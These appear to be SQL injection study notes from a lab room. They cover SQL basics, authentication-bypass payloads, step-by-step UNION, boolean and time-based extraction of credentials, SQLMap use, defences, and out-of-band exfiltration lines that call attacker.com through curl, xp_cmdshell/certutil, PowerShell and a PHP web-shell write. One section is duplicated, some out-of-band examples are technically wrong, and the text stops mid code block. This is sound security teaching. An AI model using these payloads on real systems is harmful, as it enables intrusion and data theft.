# **1. SQL Injection (SQLi)**

---

## **📌 1.1 What is SQL Injection?**

**SQL Injection (SQLi)** is a web application attack where **malicious SQL queries** are executed against a database. It occurs when **user input is not properly validated**, allowing an attacker to:

- **Steal sensitive data** (user credentials, payment details, etc.).
- **Modify or delete records** (alter application functionality).
- **Bypass authentication** (login as admin without credentials).
- **Execute administrative database commands** (e.g., shutting down the database).

### **🔹 Why is SQLi so Dangerous?**

- **Affects millions of websites** (poorly coded applications are vulnerable).
- **Potential full database compromise** (attackers gain complete control).
- **Easy to automate** (attackers use tools like SQLMap for quick exploitation).

---

## **📌 1.2 How Databases Work**

### **🔹 What is a Database?**

A **database** is a structured system for storing, managing, and retrieving data.

### **🔹 Common Database Management Systems (DBMS)**

|**Database**|**Description**|
|---|---|
|**MySQL**|Open-source, widely used for web applications.|
|**PostgreSQL**|Advanced, open-source database system.|
|**Microsoft SQL Server**|Used in enterprise environments.|
|**Oracle Database**|High-performance enterprise DBMS.|
|**SQLite**|Lightweight database, often used in mobile applications.|

---

## **📌 1.3 Basic SQL Commands**

SQL (Structured Query Language) is used to interact with databases.

### **🔹 Common SQL Queries**

|**Command**|**Description**|
|---|---|
|`SELECT * FROM users;`|Retrieves all data from the `users` table.|
|`INSERT INTO users (username, password) VALUES ('admin', '1234');`|Adds a new user.|
|`UPDATE users SET password='newpass' WHERE username='admin';`|Changes a user’s password.|
|`DELETE FROM users WHERE username='hacker';`|Removes a user from the database.|

---

## **📌 1.4 How SQL Injection Works**

SQLi occurs when **user input is directly included in SQL queries** without proper sanitization.

### **🔹 Example: Vulnerable Login Form**

```php
<?php
    $username = $_GET['user'];
    $password = $_GET['pass'];

    $query = "SELECT * FROM users WHERE username = '$username' AND password = '$password'";
    $result = mysqli_query($conn, $query);
?>
```

### **🔹 How an Attacker Exploits This**

If the attacker enters **`' OR 1=1 --`** as the **username**, the SQL query becomes:

```sql
SELECT * FROM users WHERE username = '' OR 1=1 --' AND password = ''
```

- **`1=1` always evaluates to TRUE**, logging in **without a valid password**.
- The **`--`** comments out the rest of the SQL query.

✅ **Result: Attacker gains access to the system!**

---

## **📌 1.5 Types of SQL Injection**

### **🔹 1️⃣ Classic SQLi**

- Direct execution of SQL commands.
- Can **extract, modify, or delete** database records.
- Example:
    
    ```sql
    ' OR '1'='1' --
    ```
    
    ✅ **Bypasses authentication**.

### **🔹 2️⃣ Error-Based SQLi**

- Exploits **database error messages** to retrieve information.
- Example:
    
    ```sql
    ' OR 1=1 ORDER BY 5 --
    ```
    
    ✅ **Helps find the number of database columns**.

### **🔹 3️⃣ Union-Based SQLi**

- Uses **`UNION`** to retrieve additional data from the database.
- Example:
    
    ```sql
    ' UNION SELECT username, password FROM users --
    ```
    
    ✅ **Steals sensitive user data**.

### **🔹 4️⃣ Blind SQLi**

- **No error messages**, attacker sends **true/false-based queries**.
- Example:
    
    ```sql
    ' AND (SELECT COUNT(*) FROM users) = 10 --
    ```
    
    ✅ **Extracts data bit by bit**.

### **🔹 5️⃣ Time-Based SQLi**

- Uses **delays (`SLEEP()`)** to detect vulnerabilities.
- Example:
    
```sql
    ' OR IF(1=1, SLEEP(5), 0) --
```
    
✅ **Detects blind SQLi vulnerabilities**.

---

## **📌 1.6 SQL Injection Attack Tools**

### **🔹 Manual Testing**

|**Method**|**Description**|
|---|---|
|**Try Basic SQL Payloads**|Inject `' OR '1'='1' --` into login fields.|
|**Check for Error Messages**|Error messages can reveal database structure.|
|**Use Time-Based Attacks**|Send `SLEEP(5)` queries to check if SQLi is possible.|

### **🔹 Automated Tools**

|**Tool**|**Description**|
|---|---|
|**SQLMap**|Automated SQL injection detection & exploitation.|
|**SQLNinja**|Exploits SQLi in **Microsoft SQL Server**.|
|**Havij**|Graphical tool for SQLi exploitation.|

#### **🔹 Example: Using SQLMap**

```bash
sqlmap -u "http://target.com/login.php?user=admin&pass=1234" --dbs
```

✅ **Finds vulnerable parameters and dumps database names**.

---

## **📌 1.7 Preventing SQL Injection**

### **🔹 Use Prepared Statements (Parameterized Queries)**

```php
<?php
    $stmt = $conn->prepare("SELECT * FROM users WHERE username=? AND password=?");
    $stmt->bind_param("ss", $username, $password);
    $stmt->execute();
?>
```

✅ **Prevents SQL Injection by treating input as data, not code**.

### **🔹 Use ORM (Object-Relational Mapping)**

- Frameworks like **SQLAlchemy (Python), Eloquent (Laravel), or Hibernate (Java)** automatically sanitize input.

### **🔹 Input Validation**

```php
<?php
    if (!ctype_alnum($_GET['username'])) {
        die("Invalid username!");
    }
?>
```

✅ **Ensures only alphanumeric input is allowed**.

### **🔹 Web Application Firewall (WAF)**

- **Cloudflare, ModSecurity** can block **SQL injection attempts** automatically.

---

## **📌 1.8 Summary**

|**Step**|**Action**|
|---|---|
|**1️⃣ Understand SQL**|Learn **basic SQL commands** and how databases work.|
|**2️⃣ Detect SQLi**|Test with `' OR '1'='1' --` and **observe responses**.|
|**3️⃣ Exploit SQLi**|Use **Union, Error, Blind, and Time-based** techniques.|
|**4️⃣ Automate Attacks**|Use **SQLMap** for testing large applications.|
|**5️⃣ Prevent SQLi**|Use **prepared statements, input validation, and WAFs**.|

✅ **SQL Injection is a powerful attack, but with proper security measures, it can be prevented!** 🚀

---
# **2. Introduction to Databases**

---

## **📌 2.1 What is a Database?**

A **database** is an organized collection of **data** stored electronically. It allows efficient **storage, retrieval, and management** of structured information.

### **🔹 Database Management System (DBMS)**

A **DBMS** is software that manages databases. It controls how data is **stored, retrieved, and manipulated**.

### **🔹 Common Relational DBMS**

|**DBMS**|**Description**|
|---|---|
|**MySQL**|Popular open-source database.|
|**PostgreSQL**|Advanced, enterprise-grade database.|
|**SQLite**|Lightweight, file-based DBMS.|
|**Microsoft SQL Server**|Used in enterprise environments.|
|**Oracle Database**|High-performance database system.|

---

## **📌 2.2 Structure of a Relational Database**

Relational Databases store data in **tables**, which are composed of **columns** and **rows**.

### **🔹 Tables**

A **table** is a structured collection of **rows and columns**, similar to an Excel spreadsheet.

#### **Example: `users` Table**

|**id**|**username**|**email**|**created_at**|
|---|---|---|---|
|1|Alice|[alice@example.com](mailto:alice@example.com)|2024-02-13|
|2|Bob|[bob@example.com](mailto:bob@example.com)|2024-02-13|

- **Columns (Fields)**: Define the type of data (e.g., `id`, `username`).
- **Rows (Records)**: Contain individual entries (e.g., Alice, Bob).

### **🔹 Columns (Fields)**

Each column stores **a specific type of data**.

- **`id`** → Integer (Auto-Increment)
- **`username`** → String (Text)
- **`email`** → String (Text)
- **`created_at`** → DateTime

### **🔹 Rows (Records)**

Each row represents a **unique data entry**.

---

## **📌 2.3 Primary Keys and Foreign Keys**

### **🔹 Primary Key**

A **Primary Key (PK)** uniquely identifies each row in a table.

- Example:
    
    ```sql
    CREATE TABLE users (
        id INT PRIMARY KEY AUTO_INCREMENT,
        username VARCHAR(50),
        email VARCHAR(100)
    );
    ```
    

### **🔹 Foreign Key**

A **Foreign Key (FK)** links two tables together.

- Example: The `orders` table references `users`.
    
    ```sql
    CREATE TABLE orders (
        order_id INT PRIMARY KEY AUTO_INCREMENT,
        user_id INT,
        FOREIGN KEY (user_id) REFERENCES users(id)
    );
    ```
    

---

## **📌 2.4 Relational vs. Non-Relational Databases**

|**Feature**|**Relational Database**|**Non-Relational Database**|
|---|---|---|
|**Data Structure**|Tables (Rows & Columns)|JSON, Key-Value, Graphs|
|**Example DBMS**|MySQL, PostgreSQL|MongoDB, Cassandra|
|**Relationships**|Uses Foreign Keys|Flexible (No strict schema)|
|**Scalability**|Vertical Scaling|Horizontal Scaling|
|**Use Cases**|Financial, CRM, ERP|Big Data, No-SQL Web Apps|

✅ **Relational DBs** are used in **structured applications** (e.g., banking). ✅ **Non-Relational DBs** are used for **flexible & large-scale data storage** (e.g., social media).

---

## **📌 2.5 How Do We Interact with Databases?**

To communicate with a database, we use **SQL (Structured Query Language)**.

### **🔹 Common SQL Commands**

|**Command**|**Description**|
|---|---|
|`SELECT`|Retrieves data from tables.|
|`INSERT`|Adds new data to a table.|
|`UPDATE`|Modifies existing records.|
|`DELETE`|Removes data from a table.|

✅ Next, we will **learn SQL commands and how to query a database**! 🚀

---
# **3. SQL Statements and Commands**

---

## **📌 3.1 Retrieving Data with `SELECT`**

The `SELECT` statement retrieves data from a database.

### **🔹 Select All Columns**

```sql
SELECT * FROM users;
```

✅ Retrieves all columns from the `users` table.

|id|username|password|
|---|---|---|
|1|jon|pass123|
|2|admin|p4ssword|
|3|martin|secret123|

### **🔹 Select Specific Columns**

```sql
SELECT username, password FROM users;
```

✅ Returns only the `username` and `password` fields.

### **🔹 Using `WHERE` Clause**

Filter data based on conditions.

```sql
SELECT * FROM users WHERE username = 'admin';
```

✅ Returns data where `username` is **admin**.

### **🔹 Excluding Data with `!=`**

```sql
SELECT * FROM users WHERE username != 'admin';
```

✅ Returns **all users except admin**.

### **🔹 Using `OR` and `AND`**

```sql
SELECT * FROM users WHERE username='admin' OR username='jon';
```

✅ Returns rows where `username` is **admin or jon**.

```sql
SELECT * FROM users WHERE username='admin' AND password='p4ssword';
```

✅ Returns **only users** where both conditions match.

### **🔹 Using `LIKE` for Pattern Matching**

|Pattern|Description|
|---|---|
|`'a%'`|Starts with 'a'|
|`'%n'`|Ends with 'n'|
|`'%mi%'`|Contains 'mi'|

```sql
SELECT * FROM users WHERE username LIKE 'a%';
```

✅ Returns **all users whose username starts with 'a'**.

```sql
SELECT * FROM users WHERE username LIKE '%mi%';
```

✅ Returns **all users whose username contains 'mi'**.

---

## **📌 3.2 Combining Results with `UNION`**

The `UNION` statement combines results from multiple tables.

### **🔹 Example: Merging Customer and Supplier Addresses**

```sql
SELECT name, address, city, postcode FROM customers 
UNION 
SELECT company, address, city, postcode FROM suppliers;
```

✅ Returns combined addresses from **customers and suppliers**.

---

## **📌 3.3 Modifying Data**

### **🔹 `INSERT` – Adding Records**

```sql
INSERT INTO users (username, password) VALUES ('bob', 'password123');
```

✅ Adds **Bob** as a new user.

### **🔹 `UPDATE` – Changing Data**

```sql
UPDATE users SET password='newpass123' WHERE username='bob';
```

✅ Updates **Bob's password**.

```sql
UPDATE users SET username='root', password='pass123' WHERE username='admin';
```

✅ Renames `admin` to `root` and changes the password.

### **🔹 `DELETE` – Removing Data**

```sql
DELETE FROM users WHERE username='martin';
```

✅ Deletes **Martin's account**.

```sql
DELETE FROM users;
```

✅ Deletes **all users** from the table.

---

🚀 **Next, we will cover SQL Injection and its exploitation techniques.**

---
# **4. SQL Injection (SQLi)**

---

## **📌 4.1 What is SQL Injection?**

SQL Injection (SQLi) is a web application vulnerability that occurs when **user-provided data** is improperly handled and inserted into an **SQL query**, allowing an attacker to manipulate the database.

### **🔹 How SQL Queries Can Be Exploited**

Consider a blog system where each entry has a **unique ID**:

```
https://website.thm/blog?id=1
```

This query could be processed as:

```sql
SELECT * FROM blog WHERE id=1 AND private=0 LIMIT 1;
```

- This SQL query retrieves the **public blog post** where `id=1`.

If an attacker modifies the **id** parameter:

```
https://website.thm/blog?id=2;--
```

This modifies the query to:

```sql
SELECT * FROM blog WHERE id=2;-- AND private=0 LIMIT 1;
```

**Effect:**

- The `--` comment **removes the filtering condition** (`private=0`), revealing **private posts**.

---

## **📌 4.2 Types of SQL Injection**

There are three primary **SQL Injection** types:

### **1️⃣ In-Band SQLi (Error-Based & Union-Based)**

**Definition:** The attacker gets **immediate feedback** from the database.

#### **🔹 Example: Error-Based SQLi**

Injecting an invalid query:

```
https://website.thm/blog?id=1' 
```

Could result in:

```
SQL syntax error: Unexpected '1''
```

**Effect:**

- Database errors **reveal table structures**, useful for further exploitation.

#### **🔹 Example: UNION-Based SQLi**

The `UNION` operator **combines results** from multiple queries.

```
https://website.thm/blog?id=1 UNION SELECT username, password FROM users;
```

**Effect:**

- The attacker retrieves **sensitive information**, like **usernames and passwords**.

---

### **2️⃣ Blind SQLi (Boolean & Time-Based)**

**Definition:** No error messages, but SQLi is confirmed by analyzing **behavior**.

#### **🔹 Boolean-Based Blind SQLi**

The attacker injects **true/false conditions**:

```
https://website.thm/blog?id=1 AND 1=1 -- (Valid Query)
https://website.thm/blog?id=1 AND 1=2 -- (Invalid Query)
```

**Effect:**

- If **content changes**, SQLi is present.

#### **🔹 Time-Based Blind SQLi**

Injecting **delays** in execution:

```
https://website.thm/blog?id=1 AND SLEEP(5) -- (MySQL)
https://website.thm/blog?id=1; WAITFOR DELAY '00:00:05' -- (SQL Server)
```

**Effect:**

- If the server **delays response**, SQLi is confirmed.

---

### **3️⃣ Out-of-Band SQLi**

**Definition:** The attacker **forces the database** to send data to an external location.

#### **🔹 Example**

Forcing **DNS lookups**:

```sql
SELECT LOAD_FILE('//attacker.com/payload');
```

**Effect:**

- The attacker gets **data leakage** via DNS/web requests.

---

🚀 **Next, we will cover SQLi exploitation techniques.**

---
# **4. SQL Injection (SQLi)**

---

## **📌 4.1 What is SQL Injection?**

SQL Injection (SQLi) is a web application vulnerability that occurs when **user-provided data** is improperly handled and inserted into an **SQL query**, allowing an attacker to manipulate the database.

### **🔹 How SQL Queries Can Be Exploited**

Consider a blog system where each entry has a **unique ID**:

```
https://website.thm/blog?id=1
```

This query could be processed as:

```sql
SELECT * FROM blog WHERE id=1 AND private=0 LIMIT 1;
```

- This SQL query retrieves the **public blog post** where `id=1`.

If an attacker modifies the **id** parameter:

```
https://website.thm/blog?id=2;--
```

This modifies the query to:

```sql
SELECT * FROM blog WHERE id=2;-- AND private=0 LIMIT 1;
```

**Effect:**

- The `--` comment **removes the filtering condition** (`private=0`), revealing **private posts**.

---

## **📌 4.2 Types of SQL Injection**

There are three primary **SQL Injection** types:

### **1️⃣ In-Band SQLi (Error-Based & Union-Based)**

**Definition:** The attacker gets **immediate feedback** from the database.

#### **🔹 Example: Error-Based SQLi**

Injecting an invalid query:

```
https://website.thm/blog?id=1' 
```

Could result in:

```
SQL syntax error: Unexpected '1''
```

**Effect:**

- Database errors **reveal table structures**, useful for further exploitation.

#### **🔹 Example: UNION-Based SQLi**

The `UNION` operator **combines results** from multiple queries.

```
https://website.thm/blog?id=1 UNION SELECT username, password FROM users;
```

**Effect:**

- The attacker retrieves **sensitive information**, like **usernames and passwords**.

---

### **2️⃣ Blind SQLi (Boolean & Time-Based)**

**Definition:** No error messages, but SQLi is confirmed by analyzing **behavior**.

#### **🔹 Boolean-Based Blind SQLi**

The attacker injects **true/false conditions**:

```
https://website.thm/blog?id=1 AND 1=1 -- (Valid Query)
https://website.thm/blog?id=1 AND 1=2 -- (Invalid Query)
```

**Effect:**

- If **content changes**, SQLi is present.

#### **🔹 Time-Based Blind SQLi**

Injecting **delays** in execution:

```
https://website.thm/blog?id=1 AND SLEEP(5) -- (MySQL)
https://website.thm/blog?id=1; WAITFOR DELAY '00:00:05' -- (SQL Server)
```

**Effect:**

- If the server **delays response**, SQLi is confirmed.

---

### **3️⃣ Out-of-Band SQLi**

**Definition:** The attacker **forces the database** to send data to an external location.

#### **🔹 Example**

Forcing **DNS lookups**:

```sql
SELECT LOAD_FILE('//attacker.com/payload');
```

**Effect:**

- The attacker gets **data leakage** via DNS/web requests.

---

🚀 **Next, we will cover SQLi exploitation techniques.**

---
# **5. In-Band SQL Injection**

---

## **📌 5.1 What is In-Band SQL Injection?**

**In-Band SQL Injection** refers to when the attacker **both exploits and retrieves data** using the **same communication channel** (e.g., a webpage). There are two types:

### **1️⃣ Error-Based SQL Injection**

- Relies on **database error messages** to retrieve information.
- Errors reveal **database structure, table names, and columns**.
- Example:
    
```sql
    https://website.thm/blog?id=1'
```
    
**Possible output:**
    
```
    SQL syntax error: Unexpected '1''
```
    
- This confirms **SQL Injection is present**.

### **2️⃣ UNION-Based SQL Injection**

- Uses the `UNION` SQL operator to **merge results** from multiple queries.
- Helps extract **large amounts of data**.

---

## **📌 5.2 Practical: Exploiting In-Band SQLi**

**Scenario:** A website allows browsing blog articles using:

```
https://website.thm/blog?id=1
```

Our goal: **Retrieve Martin’s password from the staff_users table.**

### **Step 1: Identify SQLi**

Test with a single apostrophe (`'`):

```
https://website.thm/blog?id=1'
```

- If an **error message appears**, SQL Injection is present.

### **Step 2: Determine Column Count**

Use `UNION SELECT` to find the correct number of columns:

```
https://website.thm/blog?id=1 UNION SELECT 1
```

❌ Error → Try increasing columns:

```
https://website.thm/blog?id=1 UNION SELECT 1,2
https://website.thm/blog?id=1 UNION SELECT 1,2,3
```

✅ Success at `1,2,3` → **Table has 3 columns**.

### **Step 3: Display Query Results**

Modify query to avoid real articles:

```
https://website.thm/blog?id=0 UNION SELECT 1,2,3
```

**Effect:** Instead of a valid blog post, our **injected values appear**.

### **Step 4: Get Database Name**

```
https://website.thm/blog?id=0 UNION SELECT 1,2,database()
```

**Output:** `sqli_one` (database name).

### **Step 5: Get Table Names**

```
https://website.thm/blog?id=0 UNION SELECT 1,2,group_concat(table_name) FROM information_schema.tables WHERE table_schema = 'sqli_one'
```

**Output:** `article,staff_users`

### **Step 6: Get Column Names of staff_users**

```
https://website.thm/blog?id=0 UNION SELECT 1,2,group_concat(column_name) FROM information_schema.columns WHERE table_name = 'staff_users'
```

**Output:** `id,password,username`

### **Step 7: Extract User Credentials**

```
https://website.thm/blog?id=0 UNION SELECT 1,2,group_concat(username,':',password SEPARATOR '<br>') FROM staff_users
```

**Output:**

```
martin:MySecureP@ssword!
```

🚀 **Martin's password is now retrieved!**

---

# **6. Blind SQL Injection**

---

## **📌 6.1 What is Blind SQL Injection?**

**Blind SQL Injection** occurs when **error messages and direct output are hidden** but the injection **still works**. Instead of getting immediate feedback, attackers rely on **true/false responses** or **time delays** to extract information.

---

## **📌 6.2 Authentication Bypass using Blind SQLi**

### **Scenario: Bypassing a Login Form**

Many websites use SQL queries like this to authenticate users:

```sql
SELECT * FROM users WHERE username='%username%' AND password='%password%' LIMIT 1;
```

The database either: ✅ **Returns a result** → Authentication **successful**  
❌ **Returns no result** → Authentication **failed**

Instead of guessing credentials, we manipulate the query so that it **always returns TRUE**.

### **🛠️ Exploiting Blind SQLi in Login Forms**

1️⃣ Enter the following **payload** in the **password** field:

```
' OR 1=1;--
```

**What happens?**

- The query changes to:
    
    ```sql
    SELECT * FROM users WHERE username='' AND password='' OR 1=1;--
    ```
    
- Since **`1=1` is always TRUE**, the query **returns a user**, bypassing authentication.

2️⃣ **Alternative Payloads**

- **Bypass using comments:**
    
    ```
    admin' --  
    ```
    
- **Bypass with OR condition:**
    
    ```
    ' OR 'a'='a
    ```
    
- **Bypass using case-insensitive match (for some databases):**
    
    ```
    ' OR 'a'='A
    ```
    

---

## **📌 6.3 Boolean-Based Blind SQLi**

If an application doesn't return **visible errors**, attackers use **true/false conditions** to extract information.

### **🛠️ Testing for Boolean Blind SQL Injection**

1️⃣ **True condition:**

```
' OR 1=1 --
```

✅ **If login is successful**, the injection is working.

2️⃣ **False condition:**

```
' OR 1=2 --
```

❌ **If login fails**, it confirms that our query logic is being processed.

3️⃣ **Extracting data bit by bit**

- Find if the database is **MySQL**:
    
```sql
    ' OR database() = 'mysql' --
```
    
✅ **Login successful** = DBMS is MySQL.  
❌ **Login failed** = DBMS is something else.
    
- Check if a **username exists**:
    
```sql
    ' OR (SELECT COUNT(*) FROM users WHERE username='admin') > 0 --
```
    
✅ **If login works, "admin" exists in the database.**
    

---

## **📌 6.4 Time-Based Blind SQLi**

When **no visual feedback is provided**, attackers **introduce delays** to check if an injection is successful.

### **🛠️ Example: Testing Time-Based SQLi**

1️⃣ **If the query is vulnerable, it delays execution**:

- **For MySQL:**
    
```sql
    ' OR SLEEP(5) --
```
    
- **For PostgreSQL:**
    
```sql
    ' OR pg_sleep(5) --
```
    
- **For Microsoft SQL Server:**
    
```sql
    ' OR WAITFOR DELAY '00:00:05' --
```
    

2️⃣ **How does this help?**

- **No delay** = Query isn't vulnerable.
- **Page loads after 5 seconds** = SQL Injection **confirmed**.

---

## **🚀 Summary**

- **Blind SQLi doesn't return errors** but can be detected using:
    - **Authentication bypass payloads** (`' OR 1=1 --`).
    - **Boolean-based testing** (`' OR database() = 'mysql' --`).
    - **Time-based delays** (`' OR SLEEP(5) --`).
- **Slow but powerful**, can still be used to enumerate data.

🎯 **Next Step: Out-of-Band SQL Injection!** 🚀

---
# **7. Boolean-Based SQL Injection**

---

## **📌 7.1 What is Boolean-Based SQL Injection?**

**Boolean-based SQL Injection** exploits queries that return **true or false responses**, helping attackers enumerate database content **without visible errors**.

💡 **Common Boolean Responses**:

- `true` / `false`
- `yes` / `no`
- `on` / `off`
- `1` / `0`
- API responses like `{"taken": true}` or `{"exists": false}`

Even with limited feedback, **entire databases can be enumerated** by adjusting inputs until **true responses are triggered**.

---

## **📌 7.2 Practical: Boolean-Based SQL Injection**

### **🛠️ Scenario: Enumerating Users via a Username Check API**

We analyze an API at:

```
https://website.thm/checkuser?username=admin
```

- **If username exists** → API returns: `{"taken": true}`
- **If username doesn't exist** → API returns: `{"taken": false}`

The SQL query behind this API is:

```sql
SELECT * FROM users WHERE username = '%username%' LIMIT 1;
```

Since we control **`%username%`**, we can inject SQL payloads.

---

## **📌 7.3 Step 1: Determine the Number of Columns**

Using **UNION SELECT**, we add columns **until the response changes to `true`**.

1️⃣ Start with:

```
admin123' UNION SELECT 1;--
```

**Response:** `false` → **Incorrect column count**

2️⃣ Increase columns:

```
admin123' UNION SELECT 1,2;--
```

**Response:** `false` → **Still incorrect**

3️⃣ Continue until success:

```
admin123' UNION SELECT 1,2,3;--
```

✅ **Response:** `true` → **Three columns confirmed**

---

## **📌 7.4 Step 2: Discover the Database Name**

Now, we extract the database name using `database()`.

1️⃣ Start testing:

```
admin123' UNION SELECT 1,2,3 WHERE database() LIKE '%';--
```

✅ **Response:** `true` (Wildcard `%` matches any database name)

2️⃣ Narrow down the name character by character:

```
admin123' UNION SELECT 1,2,3 WHERE database() LIKE 's%';--
```

✅ **Response:** `true` (Database starts with `s`)

- Try: `'sa%'`, `'sb%'`, `'sc%'`… until the full name is revealed.
- The final name: **`sqli_three`**

---

## **📌 7.5 Step 3: Find Table Names**

We now enumerate **tables** inside **`sqli_three`** using `information_schema.tables`.

1️⃣ Start testing:

```
admin123' UNION SELECT 1,2,3 FROM information_schema.tables WHERE table_schema='sqli_three' AND table_name LIKE 'a%';--
```

❌ **Response:** `false` → No tables start with `a`

2️⃣ Cycle through characters (`b%`, `c%`, …) until success.

3️⃣ ✅ Found table:

```
admin123' UNION SELECT 1,2,3 FROM information_schema.tables WHERE table_schema='sqli_three' AND table_name='users';--
```

---

## **📌 7.6 Step 4: Find Column Names in `users` Table**

Using `information_schema.columns`, we enumerate **column names**.

1️⃣ Start testing:

```
admin123' UNION SELECT 1,2,3 FROM information_schema.columns WHERE table_schema='sqli_three' AND table_name='users' AND column_name LIKE 'a%';
```

❌ **Response:** `false` → No column starts with `a`

2️⃣ Cycle through characters (`b%`, `c%`, …) until finding matches.

3️⃣ ✅ Found columns:

- `id`
- `username`
- `password`

---

## **📌 7.7 Step 5: Extract Credentials**

Now that we have **table and column names**, we extract **user credentials**.

### **🛠️ Find a Username**

Try:

```
admin123' UNION SELECT 1,2,3 FROM users WHERE username LIKE 'a%';
```

Cycle through (`b%`, `c%`, …) until:

```
admin123' UNION SELECT 1,2,3 FROM users WHERE username='admin';
```

✅ Found username: **`admin`**

### **🛠️ Find the Password**

Try:

```
admin123' UNION SELECT 1,2,3 FROM users WHERE username='admin' AND password LIKE 'a%';
```

Cycle through (`b%`, `c%`, …) until:

```
admin123' UNION SELECT 1,2,3 FROM users WHERE username='admin' AND password='3845';
```

✅ **Password:** **`3845`**

---

## **📌 7.8 Logging In with Stolen Credentials**

Now, we use:

- **Username:** `admin`
- **Password:** `3845`

🎯 **Login successful!** 🚀

---

## **📌 7.9 Summary**

- **Boolean-based SQLi relies on `true`/`false` responses** to extract data.
- We use **`LIKE` filters** to brute-force **database names, tables, and columns**.
- **Step-by-step enumeration** lets us steal usernames and passwords.
- **No visible errors required**—just small response changes.

🎯 **Next: Time-Based SQL Injection!** 🚀

---
# **8. Time-Based Blind SQL Injection**

---

## **📌 8.1 What is Time-Based Blind SQL Injection?**

**Time-Based SQL Injection** is similar to **Boolean-Based SQL Injection**, but instead of returning `true`/`false`, the **response time** determines success.

⏳ **How it works:**

- If a query is **successful**, the database **delays the response** (e.g., `SLEEP(5)`)
- If a query is **unsuccessful**, the response time is **instant**

🛠 **Common delay functions**:

- **MySQL** → `SLEEP(x)`
- **PostgreSQL** → `pg_sleep(x)`
- **MSSQL** → `WAITFOR DELAY '0:0:x'`

---

## **📌 8.2 Step 1: Identify the Number of Columns**

### **🛠️ Test for Column Count Using `SLEEP()`**

We start by sending a **`SLEEP(5)` test**:

```sql
admin123' UNION SELECT SLEEP(5);--
```

🚀 **Expected Result:**

- **No delay** → Incorrect column count
- **5-second delay** → Success ✅

If no delay occurs, increase columns:

```sql
admin123' UNION SELECT SLEEP(5),2;--
```

✅ **Response delayed by 5 seconds?**

- **Yes** → **Two columns confirmed!**
- **No** → Add another column:
    
```sql
    admin123' UNION SELECT SLEEP(5),2,3;--
```
    

---

## **📌 8.3 Step 2: Extract Database Name**

Now that we have **two columns**, we **enumerate database names**.

1️⃣ **Check if database starts with `u`**:

```sql
admin123' UNION SELECT SLEEP(5),2 WHERE database() LIKE 'u%';--
```

✅ **Response delayed?** → The database **starts with `u`**

2️⃣ **Brute-force each character**:

```sql
admin123' UNION SELECT SLEEP(5),2 WHERE database() LIKE 'us%';--
```

- ✅ **5-second delay** → **Next character confirmed**
- ❌ **No delay** → **Try another character**

🔁 Repeat until full name is discovered:  
✅ Final database name: **`users_db`**

---

## **📌 8.4 Step 3: Extract Table Names**

Now, we enumerate **tables** in `users_db`.

1️⃣ **Check if table name starts with `a`**:

```sql
admin123' UNION SELECT SLEEP(5),2 FROM information_schema.tables WHERE table_schema='users_db' AND table_name LIKE 'a%';--
```

✅ **5-second delay** → **Table starts with `a`**

2️⃣ **Brute-force remaining characters** until full name is found.  
✅ **Found table:** `accounts`

---

## **📌 8.5 Step 4: Extract Column Names**

Now, we enumerate **columns** in `accounts`.

1️⃣ **Check if first column starts with `u`**:

```sql
admin123' UNION SELECT SLEEP(5),2 FROM information_schema.columns WHERE table_schema='users_db' AND table_name='accounts' AND column_name LIKE 'u%';--
```

✅ **5-second delay** → **Column starts with `u`**

2️⃣ **Brute-force remaining characters** until all column names are discovered.  
✅ **Found columns:** `id`, `username`, `password`

---

## **📌 8.6 Step 5: Extract User Credentials**

Now, we retrieve **admin credentials**.

1️⃣ **Check if username starts with `a`**:

```sql
admin123' UNION SELECT SLEEP(5),2 FROM accounts WHERE username LIKE 'a%';--
```

✅ **5-second delay** → **Username starts with `a`**

2️⃣ **Extract full username** → `admin`  
3️⃣ **Extract password**:

```sql
admin123' UNION SELECT SLEEP(5),2 FROM accounts WHERE username='admin' AND password LIKE 'p%';--
```

✅ **Brute-force until full password is retrieved**  
🎯 **Password:** `pass123`

---

## **📌 8.7 Logging In with Stolen Credentials**

Using the **retrieved credentials**:

- **Username:** `admin`
- **Password:** `pass123`

🎯 **Login successful!** 🚀

---

## **📌 8.8 Summary**

- **Time-Based SQLi uses delays (`SLEEP(x)`) to confirm queries.**
- **Step-by-step enumeration** extracts **databases, tables, and columns**.
- **Brute-force approach** extracts credentials **without visible errors**.
- **No error messages needed**—only **response times matter**.

🎯 **Next: Out-of-Band SQL Injection!** 🚀

---
# **9. Out-of-Band SQL Injection (OOB-SQLi)**

---

## **📌 9.1 What is Out-of-Band SQL Injection?**

**Out-of-Band SQL Injection (OOB-SQLi)** is used when:

- The database does **not return query results** directly.
- The attacker **cannot see errors** or **delays** (as in Boolean or Time-Based SQLi).
- The attacker can **exfiltrate data through an external server** (e.g., **DNS, HTTP, FTP**).

💡 **How It Works:**

1. **Attack Channel:** A normal SQL injection payload is injected into a **vulnerable parameter**.
2. **Data Exfiltration Channel:** The database **makes an external request** (e.g., an HTTP or DNS request) to an attacker-controlled server to leak data.

---

## **📌 9.2 When is OOB-SQLi Used?**

OOB-SQLi is useful when: ✅ **Blind SQL Injection** is detected, but **Boolean or Time-Based methods don’t work**.  
✅ The database server has **network access to the internet**.  
✅ The database supports **external functions like `xp_dirtree()`, `load_file()`, `dns_lookup()`**.  
✅ The attacker controls a **listener (e.g., a web or DNS server)** to receive the leaked data.

---

## **📌 9.3 Exploiting OOB-SQLi**

### **🛠️ Step 1: Set Up an Attacker-Controlled Server**

Before launching the attack, **set up a server to receive data**.

🔹 **Using a Web Server:**

```bash
sudo python3 -m http.server 80
```

🔹 **Using a DNS Server:**

```bash
sudo nc -nlvp 53
```

_(Use a VPS or public server if the target database has outbound network access restrictions.)_

---

### **🛠️ Step 2: Test for OOB-SQLi Using External Functions**

#### **🔍 MySQL: `LOAD_FILE()` or `INTO OUTFILE`**

✅ **Read a file from the system and send it via HTTP**

```sql
SELECT LOAD_FILE('/etc/passwd') INTO OUTFILE 'http://attacker.com/log.txt';
```

✅ **Write data to an attacker-controlled server**

```sql
SELECT '<?php system($_GET["cmd"]); ?>' INTO OUTFILE 'http://attacker.com/shell.php';
```

---

#### **🔍 Microsoft SQL Server: `xp_cmdshell` + `certutil`**

✅ **Enable command execution and exfiltrate data**

```sql
EXEC xp_cmdshell 'certutil -urlcache -f http://attacker.com/log.txt';
```

✅ **Trigger an HTTP request to leak data**

```sql
EXEC xp_cmdshell 'powershell Invoke-WebRequest -Uri http://attacker.com/?data=leaked_passwords';
```

---

#### **🔍 PostgreSQL: `pg_sleep()` + `COPY`**

✅ **Send a query result via HTTP**

```sql
COPY (SELECT username || ':' || password FROM users) TO PROGRAM 'curl http://attacker.com --data @-';
```

---

#### **🔍 Oracle: `UTL_HTTP.REQUEST()`**

✅ **Trigger an HTTP request with leaked data**

```sql
